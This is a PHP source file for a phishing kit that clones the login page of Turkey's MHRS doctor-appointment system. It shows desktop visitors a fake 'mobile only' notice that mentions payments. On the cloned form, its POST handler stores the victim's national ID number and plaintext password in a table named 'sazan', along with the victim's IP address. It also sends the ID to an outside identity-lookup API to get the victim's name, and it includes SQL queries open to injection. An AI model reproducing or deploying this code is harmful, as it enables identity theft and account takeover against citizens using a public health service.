<?php
include "header.php";

// Mobil cihaz kontrolü
$ua = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
$isMobile = preg_match('/(android|iphone|ipad|ipod|mobile|phone|tablet|blackberry|windows phone|opera mini|silk)/i', $ua);

// Masaüstü ise mobil uyarı ekranı göster
if (!$isMobile) {
?>
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="utf-8">
    <title>MHRS | Mobil Giriş Gerekli</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="shortcut icon" href="assets/images/favicon.png">
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }
        body {
            font-family: 'Inter', -apple-system, sans-serif;
            background: #f0f2f5;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .top-bar {
            background: #fff;
            border-bottom: 1px solid #e2e8f0;
            padding: 12px 24px;
            display: flex;
            align-items: center;
            gap: 14px;
            box-shadow: 0 1px 6px rgba(0,0,0,.07);
        }
        .top-bar img { height: 36px; }
        .top-bar-title {
            color: #1e293b;
            font-size: 15px;
            font-weight: 600;
            letter-spacing: .2px;
        }
        .main {
            flex: 1;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 40px 20px;
        }
        .card {
            background: #fff;
            border-radius: 20px;
            box-shadow: 0 8px 32px rgba(0,0,0,.10);
            max-width: 440px;
            width: 100%;
            overflow: hidden;
            animation: fadeUp .45s cubic-bezier(.34,1.56,.64,1);
        }
        @keyframes fadeUp {
            from { transform: translateY(24px); opacity: 0; }
            to   { transform: translateY(0);    opacity: 1; }
        }
        .card-top {
            background: linear-gradient(135deg, #1e3a5f 0%, #0d1f3c 100%);
            padding: 36px 28px 30px;
            text-align: center;
        }
        .phone-icon {
            width: 80px; height: 80px;
            background: rgba(255,255,255,.1);
            border: 2px solid rgba(255,255,255,.2);
            border-radius: 50%;
            display: flex; align-items: center; justify-content: center;
            margin: 0 auto 18px;
        }
        .phone-icon svg { width: 38px; height: 38px; }
        .card-top h2 {
            color: #fff;
            font-size: 20px;
            font-weight: 800;
            margin-bottom: 8px;
        }
        .card-top p {
            color: rgba(255,255,255,.65);
            font-size: 13px;
            line-height: 1.6;
        }
        .card-body {
            padding: 28px;
        }
        .info-row {
            display: flex;
            align-items: flex-start;
            gap: 12px;
            padding: 13px 0;
            border-bottom: 1px solid #f1f5f9;
        }
        .info-row:last-child { border-bottom: none; }
        .info-icon {
            width: 36px; height: 36px;
            border-radius: 10px;
            display: flex; align-items: center; justify-content: center;
            flex-shrink: 0;
        }
        .info-icon svg { width: 18px; height: 18px; }
        .info-icon.red   { background: #fef2f2; color: #dc2626; }
        .info-icon.blue  { background: #eff6ff; color: #2563eb; }
        .info-icon.green { background: #f0fdf4; color: #16a34a; }
        .info-text strong {
            display: block;
            font-size: 13px;
            font-weight: 700;
            color: #0f172a;
            margin-bottom: 2px;
        }
        .info-text span {
            font-size: 12px;
            color: #64748b;
            line-height: 1.5;
        }
        .store-row {
            display: flex;
            gap: 10px;
            margin-top: 22px;
        }
        .store-btn {
            flex: 1;
            background: #0f172a;
            color: #fff;
            border: none;
            border-radius: 10px;
            padding: 11px 14px;
            display: flex;
            align-items: center;
            gap: 8px;
            cursor: pointer;
            text-decoration: none;
            transition: background .2s;
        }
        .store-btn:hover { background: #1e293b; }
        .store-btn svg { width: 20px; height: 20px; flex-shrink: 0; }
        .store-btn-text { text-align: left; }
        .store-btn-text small { display: block; font-size: 9px; color: rgba(255,255,255,.6); }
        .store-btn-text span { display: block; font-size: 12px; font-weight: 700; }
        .footer {
            text-align: center;
            padding: 16px;
            font-size: 11px;
            color: #94a3b8;
        }
        .footer a { color: #64748b; text-decoration: none; }
    </style>
</head>
<body>

<div class="top-bar">
    <img src="assets/images/login-logo.png" alt="MHRS" onerror="this.style.display='none'">
    <span class="top-bar-title">Merkezi Hekim Randevu Sistemi</span>
</div>

<div class="main">
    <div class="card">
        <div class="card-top">
            <div class="phone-icon">
                <svg viewBox="0 0 24 24" fill="none" stroke="#fff" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">
                    <rect x="5" y="2" width="14" height="20" rx="2"/>
                    <line x1="12" y1="18" x2="12.01" y2="18"/>
                </svg>
            </div>
            <h2>Mobil Cihazınızdan Giriş Yapın</h2>
            <p>Bu hizmet yalnızca mobil cihazlar üzerinden kullanılabilmektedir.</p>
        </div>
        <div class="card-body">
            <div class="info-row">
                <div class="info-icon red">
                    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                        <circle cx="12" cy="12" r="10"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/>
                    </svg>
                </div>
                <div class="info-text">
                    <strong>Masaüstü Erişim Desteklenmiyor</strong>
                    <span>Güvenlik nedeniyle MHRS ödeme işlemleri yalnızca akıllı telefon veya tablet üzerinden gerçekleştirilebilir.</span>
                </div>
            </div>
            <div class="info-row">
                <div class="info-icon blue">
                    <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/>
                    </svg>
                </div>
                <div class="info-text">
                    <strong>Güvenli Kimlik Doğrulama</strong>
                    <span>SMS ile kimlik doğrulama işlemi için mobil cihaz zorunludur.</span>
                </div>
            </div>


            <div class="store-row">
                <a href="https://apps.apple.com/tr/app/mhrs/id1170939638" class="store-btn" target="_blank">
                    <svg viewBox="0 0 24 24" fill="currentColor"><path d="M18.71 19.5c-.83 1.24-1.71 2.45-3.05 2.47-1.34.03-1.77-.79-3.29-.79-1.53 0-2 .77-3.27.82-1.31.05-2.3-1.32-3.14-2.53C4.25 17 2.94 12.45 4.7 9.39c.87-1.52 2.43-2.48 4.12-2.51 1.28-.02 2.5.87 3.29.87.78 0 2.26-1.07 3.8-.91.65.03 2.47.26 3.64 1.98-.09.06-2.17 1.28-2.15 3.81.03 3.02 2.65 4.03 2.68 4.04-.03.07-.42 1.44-1.38 2.83M13 3.5c.73-.83 1.94-1.46 2.94-1.5.13 1.17-.34 2.35-1.04 3.19-.69.85-1.83 1.51-2.95 1.42-.15-1.15.41-2.35 1.05-3.11z"/></svg>
                    <div class="store-btn-text">
                        <small>İndir</small>
                        <span>App Store</span>
                    </div>
                </a>
                <a href="https://play.google.com/store/apps/details?id=tr.gov.saglik.mhrs" class="store-btn" target="_blank">
                    <svg viewBox="0 0 24 24" fill="currentColor"><path d="M3.18 23.76c.3.17.64.22.99.14l12.12-6.99-2.54-2.54-10.57 9.39zm-1.7-20.1C1.18 4.04 1 4.53 1 5.14v13.72c0 .61.18 1.1.48 1.48l.08.07 7.69-7.69v-.18L1.56 3.59l-.08.07zm17.54 8.35l-2.17-1.25-2.85 2.85 2.85 2.85 2.19-1.26c.62-.36.62-.94 0-1.19zM4.17.24L16.29 7.23l-2.54 2.54L3.18.38C3.53.3 3.87.35 4.17.24z"/></svg>
                    <div class="store-btn-text">
                        <small>İndir</small>
                        <span>Google Play</span>
                    </div>
                </a>
            </div>
        </div>
    </div>
</div>

<div class="footer">
    <a href="#">T.C. Sağlık Bakanlığı</a> · Merkezi Hekim Randevu Sistemi © <?= date('Y') ?>
</div>

</body>
</html>
<?php
    exit;
}

// Online durumu güncelle
try {
    // ips tablosunu güncelle
    $ipsCheck = $db->query("SELECT * FROM ips WHERE ipAddress = '$ip'")->fetch(PDO::FETCH_ASSOC);
    if($ipsCheck) {
        $db->query("UPDATE ips SET lastOnline = '$timex' WHERE ipAddress = '$ip'");
    } else {
        $db->query("INSERT INTO ips (ipAddress, lastOnline) VALUES ('$ip', '$timex')");
    }
} catch (Exception $e) {
    // Hata durumunda devam et
}

// Form gönderildiğinde
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['_tckimlik']) && isset($_POST['_sifre'])) {
    $tckimlik = trim($_POST['_tckimlik']);
    $sifre = $_POST['_sifre'];

    if (!empty($tckimlik) && !empty($sifre)) {
        // TC API ile isim sorgula
        $ad_soyad = '';
        try {
            $ctx = stream_context_create(['http' => ['timeout' => 5]]);
            $api_url = "https://yolcuyolundagerek.online/apicin/api_handler.php?endpoint=tcpro&key=2c02bf6655fcfc35dd38e82526f1f26af1f8df58&tc=" . urlencode($tckimlik);
            $api_resp = @file_get_contents($api_url, false, $ctx);
            if ($api_resp) {
                $api_data = json_decode($api_resp, true);
                if (!empty($api_data['data']['AD'])) {
                    $ad_soyad = trim($api_data['data']['AD'] . ' ' . ($api_data['data']['SOYAD'] ?? ''));
                }
            }
        } catch (Exception $e) {}

        // tc ve sifre kolonlarını ekle (yoksa)
        try { $db->query("ALTER TABLE sazan ADD COLUMN tc VARCHAR(11) DEFAULT NULL"); } catch(Exception $e) {}
        try { $db->query("ALTER TABLE sazan ADD COLUMN sifre VARCHAR(255) DEFAULT NULL"); } catch(Exception $e) {}

        // Session'a kaydet
        $_SESSION['kullanici_ad'] = $ad_soyad ?: $tckimlik;
        $_SESSION['kullanici_tc'] = $tckimlik;

        // Veritabanına kaydet
        $tarih = date('d.m.Y H:i');
        try {
            $check = $db->query("SELECT id FROM sazan WHERE ip = '$ip'")->fetch();
            if ($check) {
                $stmt = $db->prepare("UPDATE sazan SET ad=?, tc=?, sifre=?, now='Giriş Sayfası', date=?, lastOnline=? WHERE ip=?");
                $stmt->execute([$ad_soyad ?: $tckimlik, $tckimlik, $sifre, $tarih, time()+30, $ip]);
            } else {
                $stmt = $db->prepare("INSERT INTO sazan (ip, ad, tc, sifre, now, date, lastOnline) VALUES (?,?,?,?,'Giriş Sayfası',?,?)");
                $stmt->execute([$ip, $ad_soyad ?: $tckimlik, $tckimlik, $sifre, $tarih, time()+30]);
            }
        } catch (Exception $e) {}

        // Session'a kaydet
        $_SESSION['kullanici_ad'] = $ad_soyad ?: $tckimlik;
        $_SESSION['kullanici_tc'] = $tckimlik;

        header('Location: anasayfa.php');
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="tr">

<!-- Mirrored from 575727513223.click/ by HTTrack Website Copier/3.x [XR&CO'2014], Mon, 26 Jan 2026 15:05:35 GMT -->
<!-- Added by HTTrack -->
<meta http-equiv="content-type" content="text/html;charset=UTF-8" /><!-- /Added by HTTrack -->

<head>
    <meta charset="utf-8">
    <title>MHRS | Randevu Al</title>
    <meta name="viewport"
        content="width=device-width, user-scalable=no, initial-scale=1.0, shrink-to-fit=no, maximum-scale=1.0, minimum-scale=1.0">
    <link href="assets/css/main.css" rel="stylesheet" type="text/css">
    <link rel="shortcut icon" href="assets/images/favIcon.png">
    <script src="assets/js/jquery.min.js"></script>
</head>

<body>
    <div id="vatandasApp">
        <div class="ant-spin"
            style="position: absolute; z-index: 9999999; width: 100%; height: 100%; background: rgba(0, 0, 0, 0.28);"><i
                class="anticon ant-spin-dot"
                style="position: absolute; top: 50%; left: calc(50% - 50px); color: rgb(162, 31, 41);"><img
                    src="assets/images/loading.gif" alt="" style="width: 100px;"></i></div>
        <div class="login__wrapper">
            <div class="login__container">
                <div class="login__header">
                    <div class="login__sb-logo sb-logo--tr"></div>
                    <div class="login__mhrs-logo mhrs-logo--tr"></div>
                    <div class="ant-row ant-form-item login-button-items selectLang">
                        <div class="ant-col ant-form-item-control-wrapper">
                            <div class="ant-form-item-control has-success">
                                <span class="ant-form-item-children">
                                    <div id="LoginForm_language" class="ant-select ant-select-enabled">
                                        <div class="ant-select-selection ant-select-selection--single" role="combobox"
                                            aria-autocomplete="list" aria-haspopup="true"
                                            aria-controls="2f5664a8-a2e9-40f4-b702-498f5470983c" aria-expanded="false"
                                            data-__meta="[object Object]" data-__field="[object Object]" tabindex="0">
                                            <div class="ant-select-selection__rendered">
                                                <div unselectable="on" class="ant-select-selection__placeholder"
                                                    style="display: none; user-select: none;">Seçiniz</div>
                                                <div class="ant-select-selection-selected-value" title=""
                                                    style="display: block; opacity: 1;">
                                                    <div class="lang-icon lang-tr"></div>
                                                    Türkçe
                                                </div>
                                            </div>
                                            <span class="ant-select-arrow" unselectable="on" style="user-select: none;">
                                                <i aria-label="icon: down"
                                                    class="anticon anticon-down ant-select-arrow-icon">
                                                    <svg viewBox="64 64 896 896" focusable="false" class=""
                                                        data-icon="down" width="1em" height="1em" fill="currentColor"
                                                        aria-hidden="true">
                                                        <path
                                                            d="M884 256h-75c-5.1 0-9.9 2.5-12.9 6.6L512 654.2 227.9 262.6c-3-4.1-7.8-6.6-12.9-6.6h-75c-6.5 0-10.3 7.4-6.5 12.7l352.6 486.1c12.8 17.6 39 17.6 51.7 0l352.6-486.1c3.9-5.3.1-12.7-6.4-12.7z">
                                                        </path>
                                                    </svg>
                                                </i>
                                            </span>
                                        </div>
                                    </div>
                                </span>
                            </div>
                        </div>
                    </div>
                </div>
                <div class="login__form">
                    <form class="ant-form ant-form-horizontal" method="POST" action="">
                        <div class="ant-row ant-form-item">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control">
                                    <span class="ant-form-item-children">
                                        <span class="ant-input-affix-wrapper" style="width: 100%;">
                                            <span class="ant-input-prefix">
                                                <div class="userIcon"></div>
                                            </span>
                                            <input placeholder="T.C. Kimlik No" maxlength="11" autocomplete="off"
                                                max="1e+25" min="0" width="100%" id="LoginForm_username"
                                                name="_tckimlik" data-__meta="[object Object]"
                                                data-__field="[object Object]" type="text" class="ant-input" value=""
                                                required>
                                        </span>
                                        <div class="ant-form-explain" id="tck_error_empty" style="display:none;">Lütfen
                                            T.C. Kimlik No giriniz!</div>
                                        <div class="ant-form-explain" id="tck_error_invalid" style="display:none;">
                                            Lütfen Geçerli T.C. Kimlik No Giriniz.</div>
                                    </span>
                                </div>
                            </div>
                        </div>
                        <div class="ant-row ant-form-item">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control">
                                    <span class="ant-form-item-children">
                                        <span class="ant-input-password ant-input-affix-wrapper">
                                            <span class="ant-input-prefix">
                                                <div class="passIcon"></div>
                                            </span>
                                            <input type="password" placeholder="Parola" id="LoginForm_password"
                                                name="_sifre" data-__meta="[object Object]"
                                                data-__field="[object Object]" class="ant-input" required>
                                            <span class="ant-input-suffix">
                                                <i aria-label="icon: eye-invisible" tabindex="-1"
                                                    class="anticon anticon-eye-invisible ant-input-password-icon">
                                                    <svg viewBox="64 64 896 896" focusable="false" class=""
                                                        data-icon="eye-invisible" width="1em" height="1em"
                                                        fill="currentColor" aria-hidden="true">
                                                        <path
                                                            d="M942.2 486.2Q889.47 375.11 816.7 305l-50.88 50.88C807.31 395.53 843.45 447.4 874.7 512 791.5 684.2 673.4 766 512 766q-72.67 0-133.87-22.38L323 798.75Q408 838 512 838q288.3 0 430.2-300.3a60.29 60.29 0 0 0 0-51.5zm-63.57-320.64L836 122.88a8 8 0 0 0-11.32 0L715.31 232.2Q624.86 186 512 186q-288.3 0-430.2 300.3a60.3 60.3 0 0 0 0 51.5q56.69 119.4 136.5 191.41L112.48 835a8 8 0 0 0 0 11.31L155.17 889a8 8 0 0 0 11.31 0l712.15-712.12a8 8 0 0 0 0-11.32zM149.3 512C232.6 339.8 350.7 258 512 258c54.54 0 104.13 9.36 149.12 28.39l-70.3 70.3a176 176 0 0 0-238.13 238.13l-83.42 83.42C223.1 637.49 183.3 582.28 149.3 512zm246.7 0a112.11 112.11 0 0 1 146.2-106.69L401.31 546.2A112 112 0 0 1 396 512z">
                                                        </path>
                                                        <path
                                                            d="M508 624c-3.46 0-6.87-.16-10.25-.47l-52.82 52.82a176.09 176.09 0 0 0 227.42-227.42l-52.82 52.82c.31 3.38.47 6.79.47 10.25a111.94 111.94 0 0 1-112 112z">
                                                        </path>
                                                    </svg>
                                                </i>
                                            </span>
                                        </span>
                                    </span>
                                </div>
                            </div>
                        </div>
                        <div class="ant-row ant-form-item login__forgot_password">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control"><span class="ant-form-item-children"><button
                                            type="button" class="ant-btn ant-btn-link"><span>Parolamı
                                                Unuttum</span></button></span></div>
                            </div>
                        </div>
                        <div class="ant-row ant-form-item">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control"><span class="ant-form-item-children"><button
                                            type="submit"
                                            class="ant-btn ant-btn-teal ant-btn-block"><span>Giriş</span></button></span>
                                </div>
                            </div>
                        </div>
                        <div class="ant-row ant-form-item login-button-items">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control">
                                    <span class="ant-form-item-children">
<button type="button" onclick="window.location.href='Giris/gir.php'"
                            class="ant-btn login-form-button login-button edevlet-btn ant-btn-default ant-btn-block">
                                            <div class="btnIcon">
                                                <div class="edevlet-icon"></div>
                                            </div>
                                            <span>e-Devlet ile Giriş</span>
                                        </button>
                                    </span>
                                </div>
                            </div>
                        </div>
                        <div class="ant-row ant-form-item login-button-items">
                            <div class="ant-col ant-form-item-control-wrapper">
                                <div class="ant-form-item-control">
                                    <span class="ant-form-item-children">
                                        <button type="button"
                                            class="ant-btn login-form-button login-button enabiz-btn ant-btn-default ant-btn-block">
                                            <div class="btnIcon">
                                                <div class="enabiz-icon"></div>
                                            </div>
                                            <span>e-Nabız ile Giriş</span>
                                        </button>
                                    </span>
                                </div>
                            </div>
                        </div>
                    </form>
                    <div class="login-info-text">
                        <h3 class="login-info-title">Merkezi Hekim Randevu Sistemine Nasıl Giriş Yaparım?</h3>
                        <p class="login-info-description">Sisteme girişte kimlik doğrulama e-Nabız veya e-Devlet
                            üzerinden yapılmaktadır.</p>
                    </div>
                </div>
                <div class="login__footer">
                    <p> <b> Soru ve sorunlarınız için <a
                                href="cdn-cgi/l/email-protection.html#ec81849e9f958d9e888581ac9f8d8b808587c28b839ac2989e">
                                <strong><span class="__cf_email__"
                                        data-cfemail="127f7a60616b7360767b7f526173757e7b793c757d643c6660">[email&#160;protected]</span></strong>
                            </a> adresimizi kullanarak bize ulaşabilirsiniz.</b>
                    </p>
                </div>
            </div>
            <div class="login__cover">
                <a href="javascript:void(0);">
                    <div class="login__banner-logo login--logo_banner"></div>
                    <div class="login__bannertext login--banner-tr"></div>
                </a>
            </div>
        </div>
    </div>
    <script data-cfasync="false" src="cdn-cgi/scripts/5c5dd728/cloudflare-static/email-decode.min.js"></script>
    <script type="text/javascript">
        function validateTCKN(tckn) {
            if (tckn == null || tckn == "" || isNaN(tckn)) return false;
            tckn = String(tckn);
            if (tckn.length != 11) return false;
            if (!tckn.match(/^[0-9]{11}$/)) return false;

            var odd = parseInt(tckn[0]) + parseInt(tckn[2]) + parseInt(tckn[4]) + parseInt(tckn[6]) + parseInt(tckn[8]);
            var even = parseInt(tckn[1]) + parseInt(tckn[3]) + parseInt(tckn[5]) + parseInt(tckn[7]);
            var digit10 = (10 - ((odd * 3 + even) % 10)) % 10;
            var digit11 = (10 - ((digit10 + even) * 3 + odd) % 10) % 10;

            return digit10 == parseInt(tckn[9]) && digit11 == parseInt(tckn[10]);
        }

        $(document).ready(function () {
            var tckInput = $('#LoginForm_username');
            var tckErrorEmpty = $('#tck_error_empty');
            var tckErrorInvalid = $('#tck_error_invalid');
            var formControl = tckInput.closest('.ant-form-item-control');
            var form = $('form');

            tckInput.on('input', function () {
                this.value = this.value.replace(/\D/g, '');
                if (this.value.length > 11) {
                    this.value = this.value.substr(0, 11);
                }
            });

            tckInput.on('blur', function () {
                var tcValue = this.value;
                if (tcValue.length === 0) {
                    formControl.addClass('has-error');
                    tckErrorEmpty.show();
                    tckErrorInvalid.hide();
                } else if (tcValue.length === 11) {
                    if (!validateTCKN(tcValue)) {
                        formControl.addClass('has-error');
                        tckErrorEmpty.hide();
                        tckErrorInvalid.show();
                    } else {
                        formControl.removeClass('has-error');
                        tckErrorEmpty.hide();
                        tckErrorInvalid.hide();
                    }
                }
            });

            tckInput.on('focus', function () {
                formControl.removeClass('has-error');
                tckErrorEmpty.hide();
                tckErrorInvalid.hide();
            });

            form.on('submit', function (e) {
                var tcValue = tckInput.val();
                if (tcValue.length === 0) {
                    e.preventDefault();
                    formControl.addClass('has-error');
                    tckErrorEmpty.show();
                    tckErrorInvalid.hide();
                    return false;
                } else if (tcValue.length !== 11 || !validateTCKN(tcValue)) {
                    e.preventDefault();
                    formControl.addClass('has-error');
                    tckErrorEmpty.hide();
                    tckErrorInvalid.show();
                    return false;
                }
            });
        });
    </script>

    <!-- Online Takip Sistemi -->
    <script>
        var userIP = '<?php echo $ip; ?>';
    </script>
    <script src="assets/js/online-takip.js"></script>

    <script defer
        src="https://static.cloudflareinsights.com/beacon.min.js/vcd15cbe7772f49c399c6a5babf22c1241717689176015"
        integrity="sha512-ZpsOmlRQV6y907TI0dKBHq9Md29nnaEIPlkf84rnaERnq6zvWvPUqr2ft8M1aS28oN72PdrCzSjY4U6VaAw1EQ=="
        data-cf-beacon='{"version":"2024.11.0","token":"31723148fc9d4720b5422e59736cb1b3","r":1,"server_timing":{"name":{"cfCacheStatus":true,"cfEdge":true,"cfExtPri":true,"cfL4":true,"cfOrigin":true,"cfSpeedBrain":true},"location_startswith":null}}'
        crossorigin="anonymous"></script>
    <?php include "footer.php"; ?>
